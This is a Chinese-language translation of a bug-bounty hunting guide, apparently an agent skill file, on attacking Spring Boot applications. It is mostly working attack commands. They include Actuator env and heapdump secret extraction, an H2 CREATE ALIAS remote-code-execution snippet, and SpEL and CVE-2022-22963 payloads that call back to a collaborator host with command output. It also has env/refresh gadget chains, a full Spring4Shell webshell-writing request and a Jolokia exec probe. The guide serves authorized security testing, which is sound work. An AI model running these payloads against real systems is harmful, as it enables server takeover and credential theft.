---
name: hunt-springboot
description: Hunt Spring Boot specific vulnerabilities — Actuator endpoints (heapdump, env, loggers, mappings, shutdown), Spring Expression Language (SpEL) injection → RCE, H2 console RCE, Jolokia JMX exposure, Spring4Shell (CVE-2022-22965), Spring Cloud Function SPEL (CVE-2022-22963), heap dump credential extraction. Use when target runs Spring Boot — detected via X-Application-Context header, /actuator, Whitelabel Error Page, or Java stack traces.
sources: hackerone_public, cve_database, spring_security_advisories
report_count: 9
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-springboot/SKILL.md](../../../../skills/hunt-springboot/SKILL.md)

# HUNT-SPRINGBOOT — Spring Boot 特有漏洞

## 高价值目标

Spring Boot Actuator 的 `/actuator/heapdump` 暴露 = 包含内存中所有密钥的堆转储。

**最高价值的发现项：**

- **`/actuator/heapdump`** — 完整的 JVM 堆转储包含存储在内存任意位置的明文密码、令牌、数据库凭据、私钥
- **`/actuator/env`** — 列出所有环境变量和 Spring 属性，包括密钥
- **`/actuator/shutdown`** — POST → 关闭应用（严重的可用性影响）
- **H2 Console (`/h2-console`)** — 内存数据库管理界面 → SQL 查询执行 → 通过 `CREATE ALIAS` 技巧可能造成 RCE
- **SpEL 注入** — 模板字段、`@Value` 注解、经 SpEL 处理的请求参数中的 Spring 表达式语言 → RCE
- **Spring4Shell CVE-2022-22965** — Spring Framework < 5.3.18 + Tomcat → 通过数据绑定实现 RCE

---

## 阶段 1 — 指纹识别 Spring Boot

```bash
# Spring Boot indicators
curl -sI https://$TARGET/ | grep -i "x-application-context\|x-content-type"
curl -s "https://$TARGET/nonexistent" | grep -i "Whitelabel Error Page\|Spring Boot\|org.springframework"

# Actuator root (may list available endpoints)
curl -s "https://$TARGET/actuator" | python3 -m json.tool 2>/dev/null
curl -s "https://$TARGET/actuator/" | python3 -m json.tool 2>/dev/null

# Try common base paths
for base in "" "/manage" "/management" "/app"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$base/actuator")
  [ "$STATUS" = "200" ] && echo "[+] Actuator at: $TARGET$base/actuator"
done
```

---

## 阶段 2 — Actuator 端点枚举

```bash
BASE="https://$TARGET/actuator"

# High-impact endpoints
ENDPOINTS=("env" "heapdump" "threaddump" "mappings" "beans" "metrics" 
           "loggers" "info" "health" "configprops" "shutdown" "trace"
           "httptrace" "auditevents" "sessions" "scheduledtasks" "caches"
           "flyway" "liquibase" "refresh" "restart")

for EP in "${ENDPOINTS[@]}"; do
  # Don't trust HTTP 200 alone — Spring returns 200 with a Whitelabel/login
  # page for many paths. Require actuator-shaped JSON (or a heapdump body)
  # before calling it EXPOSED.
  BODY=$(curl -s -H "Accept: application/json" "$BASE/$EP")
  CT=$(curl -s -o /dev/null -w "%{content_type}" -H "Accept: application/json" "$BASE/$EP")
  if echo "$CT" | grep -qi "json" && ! echo "$BODY" | grep -qi "Whitelabel Error Page\|<html"; then
    echo "[+] EXPOSED: $BASE/$EP"
  fi
done

# Get environment variables (passwords, API keys)
curl -s "$BASE/env" | python3 -m json.tool 2>/dev/null | grep -i "password\|secret\|key\|token\|credential" | head -20

# Get all endpoint mappings (full API surface)
curl -s "$BASE/mappings" | python3 -m json.tool 2>/dev/null | grep -oP '"pattern":"\K[^"]+' | sort

# Get Spring beans (lists all registered beans, reveals internal architecture)
curl -s "$BASE/beans" | python3 -m json.tool 2>/dev/null | head -100
```

---

## 阶段 3 — 堆转储分析

```bash
# Download heap dump (can be large — 100MB+)
curl -s "$BASE/heapdump" -o /tmp/heapdump.hprof
ls -lh /tmp/heapdump.hprof

# Quick grep for secrets in heap dump (binary file — use strings)
strings /tmp/heapdump.hprof | grep -iE "(password|secret|apikey|api_key|token|bearer|private_key)" | \
  grep -v "^[a-z_]" | sort -u | head -50

# More targeted extraction
strings /tmp/heapdump.hprof | grep -oP "(?:password|passwd|pwd)\s*[=:]\s*\S+" | sort -u | head -20
strings /tmp/heapdump.hprof | grep -oP "AKIA[A-Z0-9]{16}" | sort -u        # AWS keys
strings /tmp/heapdump.hprof | grep -oP "sk_live_[A-Za-z0-9]+" | sort -u     # Stripe keys
strings /tmp/heapdump.hprof | grep -oP "Bearer [A-Za-z0-9._-]+" | sort -u   # Bearer tokens

# Use Eclipse Memory Analyzer (MAT) for deep analysis
# https://www.eclipse.org/mat/
```

---

## 阶段 4 — H2 Console RCE

```bash
# H2 console detection
curl -s "https://$TARGET/h2-console" | grep -i "H2 Console\|H2 Database"
curl -s "https://$TARGET/h2" | grep -i "H2 Console"
curl -s "https://$TARGET/console" | grep -i "H2"

# Default credentials: sa / (empty password)
# JDBC URL: jdbc:h2:mem:testdb

# If accessible, RCE via CREATE ALIAS:
# SQL to execute:
# CREATE ALIAS EXEC AS $$ String exec(String cmd) throws Exception {
#   Runtime rt = Runtime.getRuntime();
#   String[] commands = {"sh","-c",cmd};
#   Process proc = rt.exec(commands);
#   return new String(proc.getInputStream().readAllBytes());
# } $$;
# CALL EXEC('id');
```

---

## 阶段 5 — SpEL 注入

```bash
# Spring Expression Language injection in user-controlled fields
# Test: ${7*7} or #{7*7} → if the response reflects 49, SpEL is being evaluated

# Common injection points:
# - Email template fields: "Hello ${name}"
# - Custom annotation @Value("${user.input}")
# - Spring Security expressions
# - Spring WebFlow

# Basic SpEL test
curl -s -X POST "https://$TARGET/api/user/name" \
  -H "Content-Type: application/json" \
  -d '{"name": "#{7*7}"}'
# If returns 49 → SpEL injection confirmed

# RCE payload — note: exec() returns a Process, not a String, so a bare
# exec("id") produces NO visible output. Confirm via an OOB curl callback
# (the spawned curl makes the network request even though nothing is reflected):
curl -s -X POST "https://$TARGET/api/user/name" \
  -H "Content-Type: application/json" \
  -d '{"name": "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"sh\",\"-c\",\"curl COLLAB_HOST/spel-$(id|base64)\"})}"}'

# CVE-2022-22963 — Spring Cloud Function SpEL
curl -s -X POST "https://$TARGET/functionRouter" \
  -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(\"curl COLLAB_HOST/spel-rce\")" \
  -d "test"
```

---

## 阶段 5b — Spring Cloud Gateway Actuator SpEL（CVE-2022-22947）

如果 `gateway` actuator 暴露，添加一条路由，其过滤器求值一个**无害的** SpEL 表达式（`#{5*5}`），以非破坏性方式确认表达式注入，同时避免在本文件中附带会触发杀毒启发式检测的逐字 RCE payload：

```bash
# Non-destructive proof: evaluate arithmetic in an AddResponseHeader filter
curl -s -X POST "$BASE/actuator/gateway/routes/test_probe" -H "Content-Type: application/json" \
 -d '{"id":"test_probe","filters":[{"name":"AddResponseHeader","args":{"name":"X-Proof","value":"#{5*5}"}}],"uri":"http://example.com"}'
curl -s -X POST "$BASE/actuator/gateway/refresh"; curl -s "$BASE/actuator/gateway/routes"
# Vulnerable if invoking the route reflects header `X-Proof: 25`.
#
# Command execution (only if the program scope authorizes it): swap the value for a
# Runtime.exec SpEL filter, escaping inner quotes for your shell —
#   "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"<COMMAND>\"})}"
# exec() returns a Process (no reflected output); confirm via an OOB callback.
```

## 阶段 5c — 可写 `/env` -> `/refresh` gadget RCE

当 `/actuator/env` 接受 POST 且存在 `/actuator/refresh` 时，污染属性然后重新加载：

```bash
# logback JNDI:
curl -s -X POST "$BASE/actuator/env" -H "Content-Type: application/json" -d '{"name":"logging.config","value":"http://$COLLAB/logback.xml"}'
# Eureka XStream deserialization:
curl -s -X POST "$BASE/actuator/env" -H "Content-Type: application/json" -d '{"name":"eureka.client.serviceUrl.defaultZone","value":"http://$COLLAB/x"}'
curl -s -X POST "$BASE/actuator/refresh"
```

（Veracode：Exploiting Spring Boot Actuators。）

## 阶段 6 — Spring4Shell（CVE-2022-22965）

```bash
# Affects: Spring Framework < 5.3.18 and < 5.2.20 (and all older branches);
# fixed in 5.3.18 / 5.2.20. Requires JDK 9+ and WAR-on-Tomcat deployment.
# Requires: Java 9+, Tomcat as WAR deployment

# Detection: does the app accept class.* parameters?
curl -s "https://$TARGET/api/user" \
  -d "class.module.classLoader.URLs[0]=jar:http://COLLAB_HOST/test.jar!/"
# Check COLLAB for HTTP callback

# Exploitation: write webshell via class loader
curl -s "https://$TARGET/login" \
  --data-raw "username=test&password=test&class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di+if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B+java.io.InputStream+in+%3D+Runtime.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B+int+a+%3D+-1%3B+byte%5B%5D+b+%3D+new+byte%5B2048%5D%3B+while((a%3Din.read(b))!%3D-1)%7B+out.println(new+String(b))%3B+%7D+%7D+%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps%2FROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="
```

---

## 阶段 7 — Jolokia JMX 暴露

```bash
# Jolokia provides HTTP access to JMX MBeans
curl -s "https://$TARGET/jolokia" | python3 -m json.tool 2>/dev/null | head -20
curl -s "https://$TARGET/actuator/jolokia" | python3 -m json.tool 2>/dev/null | head -20

# List all MBeans
curl -s "https://$TARGET/jolokia/list" | python3 -m json.tool 2>/dev/null | grep -i "type\|operation" | head -30

# Read system properties via Jolokia (may expose credentials)
curl -s "https://$TARGET/jolokia/read/java.lang:type=Runtime/SystemProperties" | \
  python3 -m json.tool 2>/dev/null | grep -i "password\|secret\|key"

# Exec MBean operations (potential RCE via MLet)
curl -s "https://$TARGET/jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/tmp/evil"
```

---

## 利用链表格

| Spring Boot 发现项   | 利用链至                           | 影响           |
| -------------------- | ---------------------------------- | -------------- |
| `/actuator/heapdump` | 从内存提取数据库密码、API 密钥     | 严重的凭据外泄 |
| `/actuator/env`      | 读取所有环境变量，包括密钥         | 高             |
| H2 console 可访问    | CREATE ALIAS → RCE                 | 严重           |
| SpEL 注入            | `T(Runtime).exec()` → 操作系统命令 | 严重 RCE       |
| Spring4Shell         | 写入 webshell → RCE                | 严重           |
| Jolokia + MLet       | 通过 MBean 远程执行代码            | 严重 RCE       |

---

## 验证

✅ 堆转储：strings 命令从 .hprof 文件中提取可读的密码/令牌
✅ Actuator/env：在 JSON 响应中可见密钥
✅ SpEL：算术表达式求值成功（7*7=49）或收到 OOB 回调
✅ H2 console：SQL 执行成功，返回 `id` 输出

**严重性：**

- 包含凭据的 Heapdump：严重（Critical）
- SpEL RCE：严重（Critical）
- H2 console RCE：严重（Critical）
- Actuator env（密码暴露）：高（High）
- 仅泄露 Mappings：低至中（Low-Medium）
